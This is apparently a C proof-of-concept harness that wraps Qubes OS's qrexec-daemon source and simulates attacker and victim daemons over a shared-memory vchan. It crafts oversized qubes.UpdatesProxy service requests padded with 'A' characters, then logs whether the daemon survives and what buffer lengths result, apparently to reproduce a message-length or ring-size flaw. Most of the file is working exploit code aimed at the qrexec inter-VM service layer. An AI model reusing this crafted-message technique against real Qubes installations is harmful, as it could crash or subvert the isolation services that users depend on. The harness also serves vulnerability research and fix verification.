#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

#include "h06_xenvchan_ring.h"

#define main qrexec_daemon_orig_main
#define handle_execute_service h06_orig_handle_execute_service
#include "qrexec-daemon.c"
#undef handle_execute_service
#undef main

static void h06_on_exit_close_vchan(void) {
    if (vchan) {
        h06_mark_peer_closed(vchan);
    }
}

int main(int argc, char **argv) {
    if (argc < 6) {
        fprintf(stderr, "Usage: %s <mode:attacker_daemon|victim_daemon> <shm_path> <order> <rfd> <wfd> [cmdline_arg_len]\n", argv[0]);
        return 2;
    }
    const char *mode = argv[1];
    const char *shm_path = argv[2];
    int order = atoi(argv[3]);
    int rfd = atoi(argv[4]);
    int wfd = atoi(argv[5]);

    atexit(h06_on_exit_close_vchan);

    remote_domain_id = 10;
    remote_domain_name = strcmp(mode, "attacker_daemon") == 0 ? "template-attacker" : "sys-net";
    default_user = "user";
    protocol_version = QREXEC_PROTOCOL_V4;
    vchan = h06_attach_shm_vchan(shm_path, order, false, rfd, wfd);

    if (strcmp(mode, "attacker_daemon") == 0) {
        int arg_len = atoi(argv[6]);
        libvchan_t *guest_srv = h06_attach_shm_vchan(shm_path, order, true, wfd, rfd);
        guest_srv->evt.read_fd = -1;
        guest_srv->evt.write_fd = -1;

        const char *prefix = "qubes.UpdatesProxy+";
        size_t svc_len = strlen(prefix) + (size_t)arg_len;
        size_t body_len = sizeof(struct trigger_service_params4) + svc_len + 1;
        struct msg_header hdr = { .type = MSG_TRIGGER_SERVICE4, .len = (uint32_t)body_len };
        struct trigger_service_params4 *p4 = calloc(1, body_len);
        if (!p4) abort();
        snprintf(p4->target_domain, sizeof(p4->target_domain), "@default");
        snprintf(p4->request_id.ident, sizeof(p4->request_id.ident), "SOCKET42");
        memcpy(p4->service_name, prefix, strlen(prefix));
        memset(p4->service_name + strlen(prefix), 'A', (size_t)arg_len);
        p4->service_name[svc_len] = '\0';

        if (order >= 16) {
            int s1 = libvchan_send(guest_srv, &hdr, sizeof(hdr));
            int s2 = libvchan_send(guest_srv, p4, body_len);
            printf("ATTACKER_GUEST_SEND order=%d ring=%u hdr_len=%u send_hdr=%d send_body=%d\n",
                   order, 1U << order, hdr.len, s1, s2);
            fflush(stdout);
        } else {
            int s1 = libvchan_send(guest_srv, &hdr, sizeof(hdr));
            printf("ATTACKER_GUEST_SEND order=%d ring=%u hdr_len=%u send_hdr=%d (body %u > ring)\n",
                   order, 1U << order, hdr.len, s1, hdr.len);
            fflush(stdout);
        }
        free(p4);
        munmap(guest_srv->shm_base, guest_srv->shm_len);
        free(guest_srv);

        handle_message_from_agent();
        int pending_spawned = 0;
        for (int i = 0; i <= policy_pending_max; i++) {
            if (policy_pending[i].pid > 0) {
                pending_spawned++;
                kill(policy_pending[i].pid, SIGKILL);
                waitpid(policy_pending[i].pid, NULL, 0);
                policy_pending[i].pid = 0;
            }
        }
        printf("ATTACKER_DAEMON_ALIVE order=%d hdr_len=%u policy_child_spawned=%d\n",
               order, hdr.len, pending_spawned);
        fflush(stdout);
        libvchan_close(vchan);
        vchan = NULL;
        return 0;
    }

    if (strcmp(mode, "victim_daemon") == 0) {
        for (int i = 0; i < MAX_CLIENTS; i++) {
            used_vchan_ports[i] = VCHAN_PORT_UNUSED;
            vchan_port_notify_client[i] = -1;
        }
        int arg_len = atoi(argv[6]);
        int sp[2];
        if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, sp) != 0) abort();

        const char *prefix = "DEFAULT:QUBESRPC qubes.UpdatesProxy+";
        const char *suffix = " template-attacker";
        size_t cmd_len = strlen(prefix) + (size_t)arg_len + strlen(suffix) + 1;
        char *cmd = calloc(1, cmd_len);
        if (!cmd) abort();
        memcpy(cmd, prefix, strlen(prefix));
        memset(cmd + strlen(prefix), 'A', (size_t)arg_len);
        memcpy(cmd + strlen(prefix) + (size_t)arg_len, suffix, strlen(suffix) + 1);

        struct exec_params ep = { .connect_domain = 9, .connect_port = 0 };
        struct msg_header hdr = {
            .type = MSG_EXEC_CMDLINE,
            .len = (uint32_t)(sizeof(ep) + cmd_len),
        };
        if (!write_all(sp[1], &ep, sizeof(ep)) || !write_all(sp[1], cmd, cmd_len)) abort();

        size_t effective_hdr_len = hdr.len - default_user_keyword_len_without_colon + strlen(default_user);
        printf("VICTIM_DAEMON_FORWARDING order=%d ring=%u orig_len=%u effective_hdr_len=%zu send_buf_len=%zu\n",
               order, 1U << order, hdr.len, effective_hdr_len,
               cmd_len - default_user_keyword_len_without_colon);
        fflush(stdout);

        clients[sp[0]].state = CLIENT_CMDLINE;
        int ok = handle_cmdline_body_from_client(sp[0], &hdr);
        printf("VICTIM_DAEMON_RETURNED ok=%d\n", ok);
        fflush(stdout);
        free(cmd);
        close(sp[0]);
        close(sp[1]);
        libvchan_close(vchan);
        vchan = NULL;
        return 0;
    }

    return 2;
}
